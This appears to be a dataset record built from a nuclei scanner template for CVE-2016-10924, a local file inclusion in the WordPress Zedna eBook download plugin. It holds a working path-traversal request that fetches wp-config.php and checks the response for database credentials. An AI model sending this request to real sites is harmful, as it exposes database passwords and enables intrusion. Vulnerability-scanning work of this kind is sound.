# Slot: 3dbe75cafab80b43
## Domain
security/nuclei/high

## Invariant
Wordpress Zedna eBook download <1.2 - Local File Inclusion

## Context
tags: cve2016, cve, wordpress, edb, wp-plugin, lfi, ebook, wp, wpscan, zedna_ebook_download_project, vkev, vuln
cwe: CWE-22
provenance: nuclei-templates/http/cves/2016/CVE-2016-10924.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/wp-content/plugins/ebook-download/filedownload.php?ebookdownloadurl=../../../wp-config.php']

## Gate
- word part=body values=['DB_NAME', 'DB_PASSWORD'] cond=and
- status part=body values=[200] cond=or

## Embedding
+PUF+hPq7Qv8AREE+v789P0B9QkCAxbu7AX89QPD9vryCRf5/gL3CAAO9AcG+gkFCPf79wkK+gIjC+YUBAPGFgoK8fD//Ob3Hh8OEBf89+vwBfzpBgUEAwsC+twS/uXzFPoGf+0D9OkDAvXxDv4H+xHjA/gF/f4NB/Ic/gv7BxYfGf0F+wX6+fkFDwD7BOT26hf5Dwfr+hvwEwYJDf72CAAABjL93QUPA/4J+Qz9APz8GQYK8vzzEvr08AYFGfr47/wR++/8A9okB/8Q8/wJ7ATw9P4I8+YJ7xgVFfHy7Zv69wL16BT7AwsV+evrBQIt6/wWDe7tABLzGgEQ7/4fCt3+B/YRCAsKFP3nBfkECgT2BQcIDhb48A3y7wb6/fIMAgX4J/X7FvUE+R4C7wH+/voMAQQUB/MNBfDn+ewP+6QHDxr0Bgjk9Qj4/fbzBQ4N/wz28+9ACO//CBEFAfcJDQDyBgIDD/D4EOUE9+z6/wEKCfwH/Q4SE+X4AAn1DRX+

## Metadata
- source: marked
- severity: high
